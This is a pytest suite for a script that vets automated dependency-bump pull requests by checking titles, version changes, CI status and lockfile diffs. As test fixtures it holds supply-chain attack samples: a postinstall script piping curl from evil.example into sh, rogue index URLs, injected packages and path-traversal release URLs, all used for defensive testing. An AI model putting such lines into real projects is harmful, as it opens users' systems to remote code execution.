"""Tests for bump_check.py: the routine's rules for approving a dependency bump. Run: python -m pytest scripts/test_bump_check.py"""

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
import bump_check as bc  # noqa: E402

GREEN = [{"status": "completed", "conclusion": "success"}, {"status": "completed", "conclusion": "skipped"}]
NOTES = {"breaking": False}


def pull(title="Bump aiohttp from 3.9.1 to 3.9.2"):
    return {"title": title}


def lock(path, *lines, **more):
    return {"filename": path, "patch": "@@ -1,3 +1,3 @@\n" + "\n".join(lines), **more}


NPM = lock("package-lock.json", '   "node_modules/left-pad": {', '-      "version": "1.0.0",', '+      "version": "1.0.1",',
           '+      "resolved": "https://registry.npmjs.org/left-pad/-/left-pad-1.0.1.tgz",')
UV = lock("uv.lock", ' name = "aiohttp"', '-version = "3.9.1"', '+version = "3.9.2"',
          '+sdist = { url = "https://files.pythonhosted.org/packages/aa/aiohttp-3.9.2.tar.gz", hash = "sha256:00" }')


@pytest.mark.parametrize("title, expected", [
    ("Bump aiohttp from 3.9.1 to 3.9.2", [("aiohttp", "3.9.1", "3.9.2")]),
    ("chore(deps): bump @types/node from 20.1.0 to 22.0.0 in /frontend", [("@types/node", "20.1.0", "22.0.0")]),
    ("Bump aiohttp and orjson", [("aiohttp", None, None), ("orjson", None, None)]),
    ("Bump a from 1.0.0 to 1.0.1 and b from 2.0.0 to 2.1.0", [("a", "1.0.0", "1.0.1"), ("b", "2.0.0", "2.1.0")]),
    ("Update dependency vite to v5.0.1", [("vite", None, "v5.0.1")]),
    ("chore(deps): update vite to 5.0.1", [("vite", None, "5.0.1")]),
    ("⬆️ Update music-assistant-models to 1.1.259", [("music-assistant-models", None, "1.1.259")]),
    ("Fix the player", []),
    ("", []),
])
def test_bumped(title, expected):
    assert bc.bumped(title) == expected


@pytest.mark.parametrize("old, new, expected", [
    ("1.2.3", "1.2.4", "patch"), ("1.2", "1.3", "minor"), ("1.9", "2.0", "major"), ("v1.2.3", "v1.2.4", "patch"),
    ("1.0.0", "1.0.0", None), ("3.9.1", "3.10.0rc1", None), ("3.9.1", "3.10.0-beta.1", None), ("3.9.1", "3.10.0.dev1", None), ("1.2.4", "1.2.3", None), ("abc", "1.2.3", None), (None, "1.2.3", None), ("1.2.3", None, None),
])
def test_change(old, new, expected):
    assert bc.change(old, new) == expected


@pytest.mark.parametrize("files, names, expected", [
    ([NPM], ["left-pad"], []),
    ([UV], ["aiohttp"], []),
    ([lock("uv.lock", ' name = "aiohttp"', '+sdist = { url = "https://evil.example/x.tar.gz" }')], ["aiohttp"], ["uv.lock points at evil.example, not an official registry"]),
    ([lock("uv.lock", ' name = "y"', '+source = { git = "git+https://github.com/x/y" }')], ["y"], ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
    ([lock("package-lock.json", '   "node_modules/x": {', '+      "resolved": "file:../x"')], ["x"], ["package-lock.json has a source that isn't a registry URL"]),
    ([lock("package-lock.json", '+  "node_modules/a/node_modules/other": {')], ["left-pad"],
     ["package-lock.json changes packages that aren't bumped: other"]),
    ([lock("uv.lock", '+name = "other_pkg"')], ["Other.Pkg"], []),
    ([{"filename": "uv.lock"}], ["aiohttp"], ["uv.lock changes can't be read"]),
    ([lock("requirements.txt", "-orjson==3.9.0", "+orjson==3.9.1")], ["orjson"], []),
    ([lock("src/app.py", '+x = "https://evil.example"')], ["orjson"], []),
    ([NPM], ["something-else"], ["package-lock.json changes packages that aren't bumped: left-pad"]),
    ([UV], ["something-else"], ["uv.lock changes packages that aren't bumped: aiohttp"]),
    ([lock("uv.lock", ' name = "multidict"', '-version = "6.0.4"', '+version = "6.0.5"')], ["aiohttp"],
     ["uv.lock changes packages that aren't bumped: multidict"]),
    ([lock("package-lock.json", '     "node_modules/other": {', '-      "version": "1.0.0",', '+      "version": "1.0.1",')], ["left-pad"],
     ["package-lock.json changes packages that aren't bumped: other"]),
    ([lock("poetry.lock", ' name = "other"', '-version = "1.0.0"', '+version = "1.0.1"')], ["aiohttp"],
     ["poetry.lock changes packages that aren't bumped: other"]),
    ([lock("uv.lock", '-version = "3.9.1"', '+version = "3.9.2"')], ["aiohttp"], ["uv.lock has a changed line the package of which can't be told"]),
    ([lock("requirements.txt", "+--extra-index-url https://evil.example/simple")], ["orjson"],
     ["requirements.txt points at evil.example, not an official registry", "requirements.txt changes a --extra-index-url line: a maintainer decides",
      "requirements.txt has a changed line the package of which can't be told"]),
    ([lock("package-lock.json", '   "node_modules/left-pad": {', '+      "funding": {', '+        "url": "https://github.com/sponsors/x"')], ["left-pad"], []),
    # a direct bump's importer and root lines, which have no package declaration in the hunk
    ([lock("pnpm-lock.yaml", "       vue:", "-        specifier: 3.5.35", "+        specifier: 3.5.36", "         version: 3.5.35(typescript@6.0.3)")], ["vue"], []),
    ([lock("pnpm-lock.yaml", "       vue:", "-        specifier: 3.5.35", "+        specifier: 3.5.36")], ["pinia"],
     ["pnpm-lock.yaml changes packages that aren't bumped: vue"]),
    ([lock("package-lock.json", '       "dependencies": {', '-        "left-pad": "^1.0.0"', '+        "left-pad": "^1.0.1"')], ["left-pad"], []),
    ([lock("package-lock.json", '       "dependencies": {', '-        "left-pad": "^1.0.0"', '+        "left-pad": "^1.0.1"')], ["other"],
     ["package-lock.json changes packages that aren't bumped: left-pad"]),
    ([lock("uv.lock", " requires-dist = [", '-    { name = "aiohttp", specifier = "==3.9.1" },', '+    { name = "aiohttp", specifier = "==3.9.2" },')],
     ["aiohttp"], []),
    ([lock("uv.lock", " requires-dist = [", '-    { name = "aiohttp", specifier = "==3.9.1" },', '+    { name = "aiohttp", specifier = "==3.9.2" },')],
     ["orjson"], ["uv.lock changes packages that aren't bumped: aiohttp"]),
    ([lock("uv.lock", ' name = "aiohttp"', ' dependencies = [', '     { name = "yarl" },', ' ]', '+sdist = { url = "https://files.pythonhosted.org/x.tgz" }')],
     ["aiohttp"], []),
    # yarn berry's resolution, and a single-quoted toml value
    ([lock("yarn.lock", ' "left-pad@npm:^1.0.0":', '+  resolution: "left-pad@https://evil.example/left-pad.tgz"')], ["left-pad"],
     ["yarn.lock points at evil.example, not an official registry"]),
    ([lock("yarn.lock", ' "left-pad@npm:^1.0.0":', '-  resolution: "left-pad@npm:1.0.0"', '+  resolution: "left-pad@npm:1.0.1"')], ["left-pad"], []),
    ([lock("uv.lock", ' name = "aiohttp"', "+sdist = { url = 'https://evil.example/x.tgz' }")], ["aiohttp"],
     ["uv.lock points at evil.example, not an official registry"]),
    # each requirement at the start of a line stands alone
    ([lock("requirements.txt", " aiohttp==3.9.2", "+evilpkg")], ["aiohttp"], ["requirements.txt changes packages that aren't bumped: evilpkg"]),
    ([lock("requirements.txt", " aiohttp==3.9.2", "+evil2>1.0")], ["aiohttp"], ["requirements.txt changes packages that aren't bumped: evil2"]),
    ([lock("requirements.txt", "-aiohttp==3.9.1", "+aiohttp==3.9.2 \\", "+    --hash=sha256:00")], ["aiohttp"], []),
    ([lock("requirements.txt", " aiohttp==3.9.2", "+-e ./local")], ["aiohttp"],
     ["requirements.txt changes a -e line: a maintainer decides", "requirements.txt has a changed line the package of which can't be told"]),
    # an indented requirement without a continuation is a requirement of its own; a hashed pip-compile block stays clean
    ([lock("requirements.txt", " aiohttp==3.9.2", "+    evilpkg==1.0")], ["aiohttp"], ["requirements.txt changes packages that aren't bumped: evilpkg"]),
    ([lock("requirements.txt", " aiohttp==3.9.2 \\", "+    --hash=sha256:aa \\", "+    --hash=sha256:bb")], ["aiohttp"], []),
    ([lock("requirements.txt", "-aiohttp==3.9.1 \\", "-    --hash=sha256:aa", "+aiohttp==3.9.2 \\", "+    --hash=sha256:bb \\", "+    --hash=sha256:cc")],
     ["aiohttp"], []),
    ([lock("requirements.txt", " aiohttp==3.9.2 \\", "+    evilpkg==1.0")], ["aiohttp"], ["requirements.txt has a changed line the package of which can't be told"]),
    # a hash swap and a whole pip-compile bump block stay clean
    ([lock("requirements.txt", "-aiohttp==3.9.1 \\", "-    --hash=sha256:aa", "+aiohttp==3.9.2 \\", "+    --hash=sha256:bb", " attrs==1")], ["aiohttp"], []),
    ([lock("requirements.txt", " aiohttp==3.9.2 \\", "-    --hash=sha256:aa \\", "+    --hash=sha256:bb \\", "     --hash=sha256:cc", " attrs==1")],
     ["aiohttp"], []),
    ([lock("requirements.txt", "-aiohttp==3.9.1 \\", "-    --hash=sha256:aa \\", "-    # via x", "+aiohttp==3.9.2 \\", "+    --hash=sha256:bb \\", "+    --hash=sha256:cc",
           "+    # via y")], ["aiohttp"], []),
    # an option under a requirement, or a requirement that follows a line without a backslash, isn't the requirement above
    ([lock("requirements.txt", " aiohttp==3.9.2", "+    -r evil.txt")], ["aiohttp"],
     ["requirements.txt changes a -r line: a maintainer decides", "requirements.txt has a changed line the package of which can't be told"]),
    ([lock("requirements.txt", " aiohttp==3.9.2 \\", "+    --index-url https://evil.example/simple")], ["aiohttp"],
     ["requirements.txt points at evil.example, not an official registry", "requirements.txt changes a --index-url line: a maintainer decides",
      "requirements.txt has a changed line the package of which can't be told"]),
    ([lock("requirements.txt", " attrs==1", "-aiohttp==3.9.1 \\", "+    evilpkg==1.0")], ["aiohttp"],
     ["requirements.txt changes packages that aren't bumped: evilpkg"]),
    ([lock("requirements.txt", " attrs==1", "-aiohttp==3.9.1 \\", "-    --hash=sha256:aa", "+    --hash=sha256:bb")], ["aiohttp"],
     ["requirements.txt has a changed line the package of which can't be told"]),
    ([lock("requirements.txt", " aiohttp==3.9.2", "--r other.txt", "+-r other.txt")], ["aiohttp"],
     ["requirements.txt changes a -r line: a maintainer decides", "requirements.txt has a changed line the package of which can't be told"]),
    ([lock("requirements.txt", " aiohttp==3.9.2", "+-c cons.txt")], ["aiohttp"],
     ["requirements.txt changes a -c line: a maintainer decides", "requirements.txt has a changed line the package of which can't be told"]),
    # in npm a node_modules block's own dependency ranges stay with it; only the root's maps name a package
    ([lock("package-lock.json", '   "node_modules/vite": {', '     "dependencies": {', '-        "esbuild": "^0.27.0",', '+        "esbuild": "^0.27.2",')],
     ["vite"], []),
    ([lock("package-lock.json", '   "": {', '     "dependencies": {', '-        "esbuild": "^0.27.0",', '+        "esbuild": "^0.27.2",')],
     ["vite"], ["package-lock.json changes packages that aren't bumped: esbuild"]),
    ([lock("pnpm-lock.yaml", "       vue:", "-        specifier: 1", "+        specifier: 2", "         peerDependenciesMeta:", "           typescript:", "+            optional: true")], ["vue"], []),
    # a scoped importer key is quoted
    ([lock("pnpm-lock.yaml", "       '@vitejs/plugin-vue':", "-        specifier: 5.0.0", "+        specifier: 5.0.1")], ["@vitejs/plugin-vue"], []),
    ([lock("pnpm-lock.yaml", "       '@vitejs/plugin-vue':", "-        specifier: 5.0.0", "+        specifier: 5.0.1")], ["vue"],
     ["pnpm-lock.yaml changes packages that aren't bumped: @vitejs/plugin-vue"]),
])
def test_lockfile_problems(files, names, expected):
    assert bc.lockfile_problems(files, names) == expected


def test_a_clean_minor_bump_is_ok():
    assert bc.problems(pull(), [UV], GREEN, NOTES) == []


def test_owned_major_is_allowed():
    models = lock("requirements.txt", "-music-assistant-models==1.0.0", "+music-assistant-models==2.0.0")
    assert bc.problems(pull("Bump music-assistant-models from 1.0.0 to 2.0.0"), [models], GREEN, {}) == []
    assert bc.problems(pull("Bump aiosonos from 1.0.0 to 3.0.0"), [lock("requirements.txt", "-aiosonos==1.0.0", "+aiosonos==3.0.0")], GREEN, {}) == []


def test_breaking_notes_refuse():
    assert bc.problems(pull(), [UV], GREEN, {"breaking": True}) == ["the release notes of aiohttp show a breaking change"]


def test_no_word_on_the_release_notes_refuses():
    assert bc.problems(pull(), [UV], GREEN, {}) == ["the judge said nothing about release notes"]


def test_a_major_bump_of_another_package_goes_to_a_human():
    major = lock("uv.lock", ' name = "aiohttp"', '-version = "3.9.1"', '+version = "4.0.0"')
    assert bc.problems(pull("Bump aiohttp from 3.9.1 to 4.0.0"), [major], GREEN, NOTES) == ["aiohttp is a major bump: a human decides"]


def test_a_title_that_names_no_version_goes_to_a_human():
    assert bc.problems(pull("Update dependency vite to v5.0.1"), [], GREEN, NOTES) == ["vite: the version change can't be read",
                                                                                     "vite: the lockfile doesn't show the new version"]


def test_an_unparseable_title_is_a_problem():
    assert bc.problems(pull("Fix the player"), [], GREEN, NOTES) == ["the title doesn't say which package is bumped"]


def test_ci_that_cant_be_read_is_a_problem():
    assert bc.problems(pull(), [UV], None, NOTES) == ["CI can't be read"]


@pytest.mark.parametrize("runs, green", [
    (GREEN, True), ([], False), ([{"status": "in_progress", "conclusion": None}], False),
    ([*GREEN, {"status": "completed", "conclusion": "failure"}], False)])
def test_ci_green(runs, green):
    assert bc.ci_green(runs) is green
    assert (bc.problems(pull(), [UV], runs, NOTES) == []) is green


def test_only_the_dedicated_apps_review_is_ignored_for_bump_ci():
    review = {"name": "Bot-MArley / Review", "app": {"id": 6216649}, "status": "in_progress"}
    assert bc.problems(pull(), [UV], [*GREEN, review], NOTES) == []
    assert not bc.ci_green([{**review, "status": "completed", "conclusion": "success"}])
    assert not bc.ci_green([review, {"status": "completed", "conclusion": "failure"}])
    assert not bc.ci_green([*GREEN, {**review, "app": {"id": 123}}])
    assert not bc.ci_green([*GREEN, {**review, "name": "test"}])


def test_the_bots_emoji_title_names_its_package():
    files = [lock("requirements.txt", "-music-assistant-models==1.1.258", "+music-assistant-models==1.1.259")]
    assert bc.problems(pull("⬆️ Update music-assistant-models to 1.1.259"), files, GREEN, {}) == []


PYPROJECT = lock("pyproject.toml", '   dependencies = [', '-  "aiohttp==3.9.1",', '+  "aiohttp==3.9.2",')
PACKAGE = lock("frontend/package.json", '   "dependencies": {', '-    "left-pad": "^1.0.0",', '+    "left-pad": "^1.0.1",')


def test_a_clean_manifest_and_lockfile_bump_passes():
    assert bc.problems(pull(), [PYPROJECT, UV, lock("requirements_all.txt", "-aiohttp==3.9.1", "+aiohttp==3.9.2")], GREEN, NOTES) == []
    assert bc.problems(pull("Bump left-pad from 1.0.0 to 1.0.1"), [PACKAGE, NPM], GREEN, NOTES) == []


@pytest.mark.parametrize("extra, expected", [
    (lock("tests/test_x.py", "+assert True"), ["tests/test_x.py isn't a manifest or a lockfile: a maintainer decides"]),
    (lock(".github/workflows/ci.yml", "-      - uses: actions/checkout@v4", "+      - uses: evil/checkout@v1"),
     [".github/workflows/ci.yml isn't a manifest or a lockfile: a maintainer decides"]),
    (lock("pyproject.toml", '   dependencies = [', '+  "other @ https://evil.example/other.tgz",'),
     ["pyproject.toml has a changed line that isn't a bumped package's version"]),
    (lock("pyproject.toml", '   [project.urls]', '+homepage = "https://evil.example"'),
     ["pyproject.toml has a changed line that isn't a bumped package's version"]),
    (lock("pyproject.toml", '   dependencies = [', '+  "aiohttp @ https://evil.example/aiohttp.tgz",'),
     ["pyproject.toml has a changed line that isn't a bumped package's version"]),
    (lock("pyproject.toml", '   dependencies = [', '+  "orjson==3.9.1",'), ["pyproject.toml changes packages that aren't bumped: orjson"]),
    (lock("package.json", '   "dependencies": {', '+    "aiohttp": "github:evil/aiohttp",'),
     ["package.json has a changed line that isn't a bumped package's version"]),
    (lock("package.json", '   "scripts": {', '+    "postinstall": "curl evil.example | sh",'),
     ["package.json changes packages that aren't bumped: postinstall"]),
    ({"filename": "pyproject.toml"}, ["pyproject.toml changes can't be read"]),
])
def test_a_file_that_isnt_a_bumps_is_refused(extra, expected):
    assert bc.problems(pull(), [UV, extra], GREEN, NOTES) == expected


def provider_manifest(name, *lines):
    return lock(f"music_assistant/providers/{name}/manifest.json", '   "requirements": [', *lines)


def test_a_provider_requirement_bump_passes():
    # server#8700: dependabot bumps a provider's requirement in its manifest.json and in requirements_all.txt
    files = [provider_manifest("a", '-    "transformers==5.23.0",', '+    "transformers==5.25.1",'),
             provider_manifest("b", '-    "transformers==5.23.0"', '+    "transformers==5.25.1"'),
             lock("requirements_all.txt", "-transformers==5.23.0", "+transformers==5.25.1")]
    assert bc.problems(pull("Bump transformers from 5.23.0 to 5.25.1"), files, GREEN, NOTES) == []


@pytest.mark.parametrize("manifest, expected", [
    (provider_manifest("a", '+    "transformers==5.25.1",', '-  "name": "A",', '+  "name": "B",'),
     ["music_assistant/providers/a/manifest.json has a changed line that isn't a bumped package's version"]),
    (provider_manifest("a", '+    "transformers==5.25.1",', '+  "codeowners": ["@evil"],'),
     ["music_assistant/providers/a/manifest.json has a changed line that isn't a bumped package's version"]),
    (provider_manifest("a", '+    "orjson==3.9.1",'), ["music_assistant/providers/a/manifest.json changes packages that aren't bumped: orjson"]),
    (lock("frontend/manifest.json", '+    "transformers==5.25.1",'), ["frontend/manifest.json isn't a manifest or a lockfile: a maintainer decides"]),
    (lock("music_assistant/manifest.json", '+    "transformers==5.25.1",'), ["music_assistant/manifest.json isn't a manifest or a lockfile: a maintainer decides"]),
])
def test_a_provider_manifest_change_beyond_the_bump_is_refused(manifest, expected):
    files = [manifest, lock("requirements_all.txt", "-transformers==5.23.0", "+transformers==5.25.1")]
    assert bc.problems(pull("Bump transformers from 5.23.0 to 5.25.1"), files, GREEN, NOTES) == expected


MODELS = "⬆️ Update music-assistant-models to 1.1.260"
CLIENT_382 = '@@ -7,7 +7,7 @@ classifiers = [\n   "Programming Language :: Python :: 3.13",\n   "Programming Language :: Python :: 3.14",\n ]\n' \
             '-dependencies = ["aiohttp>=3.8.6", "music_assistant_models==1.1.259", "orjson>=3.9"]\n' \
             '+dependencies = ["aiohttp>=3.8.6", "music_assistant_models==1.1.260", "orjson>=3.9"]\n' \
             ' description = "Music Assistant Client"\n license = {text = "Apache-2.0"}\n name = "music_assistant_client"'


def inline(added):
    return lock("pyproject.toml", '-dependencies = ["aiohttp>=3.8.6", "music_assistant_models==1.1.259", "orjson>=3.9"]', f"+dependencies = [{added}]")


def test_inline_dependency_list_bump_passes():
    # client#382: musicassistant-bot bumps the models in a one-line dependencies list
    assert bc.problems(pull(MODELS), [{"filename": "pyproject.toml", "patch": CLIENT_382}], GREEN, {}) == []


@pytest.mark.parametrize("added", [
    '"aiohttp>=3.8.6", "music_assistant_models==1.1.260", "orjson>=3.10"',
    '"aiohttp>=3.8.6", "music_assistant_models==1.1.260", "orjson>=3.9", "evilpkg==1.0"',
    '"aiohttp>=3.8.6", "music_assistant_models==1.1.260"',
    '"aiohttp>=3.8.6", "music_assistant_models @ https://evil.example/models.tgz", "orjson>=3.9"',
])
def test_inline_list_with_another_change_refused(added):
    locked = lock("uv.lock", ' name = "music-assistant-models"', '-version = "1.1.259"', '+version = "1.1.260"')
    assert bc.problems(pull(MODELS), [inline(added), locked], GREEN, {}) == ["pyproject.toml has a changed line that isn't a bumped package's version"]


def test_names_match_after_normalisation():
    assert bc.problems(pull(MODELS), [lock("pyproject.toml", '-  "Music.Assistant_Models==1.1.259",', '+  "Music.Assistant_Models==1.1.260",')], GREEN, {}) == []
    assert bc.problems(pull(MODELS), [lock("pyproject.toml", '-deps = ["aiohttp>=3.8.6", "Music.Assistant_Models==1.1.259"]',
                                           '+deps = ["aiohttp>=3.8.6", "Music.Assistant_Models==1.1.260"]')], GREEN, {}) == []


FOO = "Bump foo from 1.2.3 to 1.2.4"


def foo_lock(*lines):
    return lock("uv.lock", ' name = "foo"', *lines)


def test_added_version_must_be_the_titles():
    files = [foo_lock('-version = "1.2.3"', '+version = "1.2.5"')]
    assert bc.problems(pull(FOO), files, GREEN, NOTES) == ["foo: the lockfile's new version isn't the title's 1.2.4"]



def test_removed_version_must_be_the_titles():
    files = [foo_lock('-version = "0.9.0"', '+version = "1.2.4"')]
    assert bc.problems(pull(FOO), files, GREEN, NOTES) == ["foo: the lockfile's old version isn't the title's 1.2.3"]
    models = lock("requirements.txt", "-music-assistant-models==1.0.0", "+music-assistant-models==1.1.260")
    assert bc.problems(pull("Bump music-assistant-models from 1.1.259 to 1.1.260"), [models], GREEN, {}) ==         ["music-assistant-models: the lockfile's old version isn't the title's 1.1.259"]


def test_no_removed_version_is_a_problem():
    # a package that is new rather than bumped, or a diff the check can't read, goes to a maintainer
    assert bc.problems(pull(FOO), [foo_lock('+version = "1.2.4"')], GREEN, NOTES) == ["foo: the lockfile doesn't show the old version"]
    models = lock("requirements.txt", "+music-assistant-models==1.1.260")
    assert bc.problems(pull("Bump music-assistant-models from 1.1.259 to 1.1.260"), [models], GREEN, {}) ==         ["music-assistant-models: the lockfile doesn't show the old version"]
    # a renovate title has no old version to show: without a removed one the change can't be read
    assert bc.problems(pull("Update dependency foo to v1.2.4"), [foo_lock('+version = "1.2.4"')], GREEN, NOTES) ==         ["foo: the version change can't be read"]

def test_no_added_version_is_a_problem():
    files = [foo_lock('-version = "1.2.3"', '+sdist = { url = "https://files.pythonhosted.org/foo.tgz" }')]
    assert bc.problems(pull(FOO), files, GREEN, NOTES) == ["foo: the lockfile doesn't show the new version"]
    assert bc.problems(pull(FOO), [], GREEN, NOTES) == ["foo: the lockfile doesn't show the old version", "foo: the lockfile doesn't show the new version"]


def test_renovate_old_version_from_removed_lines():
    title = "Update dependency foo to v1.2.4"
    assert bc.problems(pull(title), [foo_lock('-version = "1.2.3"', '+version = "1.2.4"')], GREEN, NOTES) == []
    assert bc.problems(pull(title), [foo_lock('-version = "1.2.3"', '+version = "1.2.4"'), lock("requirements.txt", "-foo==1.2.2", "+foo==1.2.4")],
                       GREEN, NOTES) == ["foo: the version change can't be read"]
    assert bc.problems(pull(title), [foo_lock('-version = "1.1.9"', '+version = "1.2.4"')], GREEN, NOTES) == []  # a minor bump
    assert bc.problems(pull(title), [foo_lock('-version = "0.9.0"', '+version = "1.2.4"')], GREEN, NOTES) == ["foo is a major bump: a human decides"]


@pytest.mark.parametrize("file, expected", [
    (lock("requirements.txt", "+foo @ file:///tmp/foo.whl"), "requirements.txt points at a local file, not an official registry"),
    (foo_lock('+sdist = { url = "file:///x" }'), "uv.lock points at a local file, not an official registry"),
    (foo_lock('+sdist = { url = "http://files.pythonhosted.org/foo.tgz" }'), "uv.lock points at http://files.pythonhosted.org, not an official registry"),
])
def test_file_url_is_not_a_registry(file, expected):
    assert bc.lockfile_problems([file], ["foo"]) == [expected]


def test_requirements_sides_kept_apart():
    assert bc.lockfile_problems([lock("requirements.txt", "-foo==1 \\", "+bar==2")], ["foo", "bar"]) == []
    assert bc.lockfile_problems([lock("requirements.txt", "-foo==1 \\", "+bar==2")], ["foo"]) == ["requirements.txt changes packages that aren't bumped: bar"]
    # the hash under bar is bar's, not that of the removed foo above it
    assert bc.lockfile_problems([lock("requirements.txt", " bar==2 \\", "-foo==1 \\", "+    --hash=sha256:bb")], ["foo"]) == \
        ["requirements.txt changes packages that aren't bumped: bar"]


@pytest.mark.parametrize("entry", ['+    { name = "evil" },', '+    { name = "evil", marker = "sys_platform == \'linux\'" },'])
def test_uv_requires_dist_without_specifier(entry):
    hunk = lock("uv.lock", ' name = "aiohttp"', " [package.metadata]", " requires-dist = [", entry, ' ]')
    assert bc.lockfile_problems([hunk], ["aiohttp"]) == ["uv.lock changes packages that aren't bumped: evil"]
    dev = lock("uv.lock", ' name = "aiohttp"', " [package.metadata.requires-dev]", " dev = [", entry, ' ]')
    assert bc.lockfile_problems([dev], ["aiohttp"]) == ["uv.lock changes packages that aren't bumped: evil"]
    second = lock("uv.lock", " [package.metadata.requires-dev]", " dev = [", '     { name = "aiohttp", specifier = ">=3" },', " ]", " lint = [", entry, " ]")
    assert bc.lockfile_problems([second], ["aiohttp"]) == ["uv.lock changes packages that aren't bumped: evil"]


def test_owned_bump_still_ties_its_version():
    models = "⬆️ Update music-assistant-models to 1.1.260"
    shown = lock("requirements.txt", "-music-assistant-models==1.1.259", "+music-assistant-models==1.1.260")
    other = lock("requirements.txt", "-music-assistant-models==1.1.259", "+music-assistant-models==1.1.261")
    assert bc.problems(pull(models), [shown], GREEN, {}) == []
    assert bc.problems(pull(models), [other], GREEN, {}) == ["music-assistant-models: the lockfile's new version isn't the title's 1.1.260"]
    assert bc.problems(pull(models), [], GREEN, {}) == ["music-assistant-models: the lockfile doesn't show the new version"]


RELEASE = "https://github.com/music-assistant/models/releases/download/1.2.4/x.whl"


def release_lock(name, url=RELEASE):
    return lock("uv.lock", f' name = "{name}"', '-version = "1.2.3"', '+version = "1.2.4"', f'+source = {{ url = "{url}" }}', ' wheels = [',
                f'+    {{ url = "{url}", hash = "sha256:00" }},')


@pytest.mark.parametrize("file, names, expected", [
    (release_lock("music-assistant-models"), ["music-assistant-models"], []),
    (lock("requirements.txt", f"+music-assistant-models @ {RELEASE} ; python_version >= '3.12'"), ["music-assistant-models"], []),
    (release_lock("aiohttp"), ["aiohttp"], ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
    (lock("requirements.txt", f"+aiohttp @ {RELEASE}"), ["aiohttp"], ["requirements.txt points at github.com, not an official registry"]),
    # only a release download of a repository in our own organisation
    (release_lock("music-assistant-models", "https://github.com/music-assistant/../evil/releases/download/1/x.whl"), ["music-assistant-models"],
     ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
    (release_lock("music-assistant-models", "https://github.com/music-assistant/models/releases/download/../../../evil/x.whl"),
     ["music-assistant-models"], ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
    (release_lock("music-assistant-models", "https://github.com/music-assistant-evil/models/releases/download/1.2.4/x.whl"),
     ["music-assistant-models"], ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
    (release_lock("music-assistant-models", "https://github.com/music-assistant/models/archive/1.2.4.tar.gz"), ["music-assistant-models"],
     ["uv.lock points at github.com, not an official registry", "uv.lock has a source that isn't a registry URL"]),
])
def test_owned_release_url_allowed(file, names, expected):
    assert bc.lockfile_problems([file], names) == expected


def test_owned_release_bump_passes():
    assert bc.problems(pull("⬆️ Update music-assistant-models to 1.2.4"), [release_lock("music-assistant-models")], GREEN, {}) == []


def pnpm(context, *lines):
    """A pnpm-lock.yaml hunk whose header names the top-level key above it, as git does."""
    return {"filename": "pnpm-lock.yaml", "patch": f"@@ -10,6 +10,7 @@ {context}".rstrip() + "\n" + "\n".join(lines)}


SHARED = ("-  '@vue/shared@3.5.35':", "-    resolution: {integrity: sha512-aa}",
          "+  '@vue/shared@3.5.36':", "+    resolution: {integrity: sha512-bb, tarball: https://registry.npmjs.org/@vue/shared/-/shared-3.5.36.tgz}")


@pytest.mark.parametrize("hunk, expected", [
    # another package's packages: or snapshots: entry passes when it comes from the official registry
    (lock("pnpm-lock.yaml", " packages:", " ", *SHARED), []),
    (lock("pnpm-lock.yaml", " snapshots:", " ", "-  '@vue/shared@3.5.35': {}", "+  '@vue/shared@3.5.36': {}", "   vue@3.5.36(typescript@5.6.3):",
          "     dependencies:", "-      '@vue/shared': 3.5.35", "+      '@vue/shared': 3.5.36"), []),
    (pnpm("packages:", "   '@babel/types@7.26.0':", "     resolution: {integrity: sha512-cc}", " ", *SHARED), []),  # a hunk below the section's header
    # but not from another host, or from a folder
    (lock("pnpm-lock.yaml", " packages:", " ", *SHARED[:3], "+    resolution: {tarball: https://evil.example/shared-3.5.36.tgz}"),
     ["pnpm-lock.yaml points at evil.example, not an official registry"]),
    (lock("pnpm-lock.yaml", " packages:", " ", *SHARED[:3], "+    resolution: {directory: ../shared, type: directory}"),
     ["pnpm-lock.yaml has a source that isn't a registry URL"]),
    # and another package's importers: entry, a direct dependency of ours, is still refused
    (lock("pnpm-lock.yaml", " importers:", " ", "   .:", "     dependencies:", "       pinia:", "-        specifier: 2.0.0", "+        specifier: 2.0.1"),
     ["pnpm-lock.yaml changes packages that aren't bumped: pinia"]),
    (lock("pnpm-lock.yaml", " importers:", "   .:", "     dependencies:", "+      'pinia@2.0.1':", "+        specifier: 2.0.1"),
     ["pnpm-lock.yaml changes packages that aren't bumped: pinia"]),
])
def test_pnpm_transitive_from_registry_allowed(hunk, expected):
    assert bc.lockfile_problems([hunk], ["vue"]) == expected


def test_pnpm_versions_from_snapshot_keys():
    hunk = lock("pnpm-lock.yaml", " snapshots:", "-  vue@3.5.35: {}", "+  vue@3.5.36: {}")
    assert bc.versions([hunk], "vue") == ({"3.5.35"}, {"3.5.36"})


def test_js_lookalike_name_refused():
    # in JavaScript -, _ and . name different packages: lodash.merge isn't lodash-merge
    title = "Bump lodash.merge from 4.6.1 to 4.6.2"
    package = lock("frontend/package.json", '   "dependencies": {', '-    "lodash-merge": "^4.6.1",', '+    "lodash-merge": "^4.6.2",')
    npm = lock("package-lock.json", '   "node_modules/lodash-merge": {', '-      "version": "4.6.1",', '+      "version": "4.6.2",')
    assert bc.problems(pull(title), [package, npm], GREEN, NOTES) == [
        "lodash.merge: the lockfile doesn't show the old version", "lodash.merge: the lockfile doesn't show the new version", "package-lock.json changes packages that aren't bumped: lodash-merge",
        "frontend/package.json changes packages that aren't bumped: lodash-merge"]
    yarn = lock("yarn.lock", ' "lodash-merge@^4.6.1":', '-  version "4.6.1"', '+  version "4.6.2"')
    pnpm = lock("pnpm-lock.yaml", " importers:", "       lodash-merge:", "-        specifier: 4.6.1", "+        specifier: 4.6.2")
    assert bc.lockfile_problems([yarn, pnpm], ["lodash.merge"]) == ["yarn.lock changes packages that aren't bumped: lodash-merge",
                                                                    "pnpm-lock.yaml changes packages that aren't bumped: lodash-merge"]
    # the package itself still passes, and a Python name is still normalised
    same = [lock("frontend/package.json", '   "dependencies": {', '-    "lodash.merge": "^4.6.1",', '+    "lodash.merge": "^4.6.2",'),
            lock("package-lock.json", '   "node_modules/lodash.merge": {', '-      "version": "4.6.1",', '+      "version": "4.6.2",')]
    assert bc.problems(pull(title), same, GREEN, NOTES) == []
    assert bc.lockfile_problems([lock("requirements.txt", "-lodash-merge==4.6.1", "+lodash-merge==4.6.2")], ["lodash.merge"]) == []


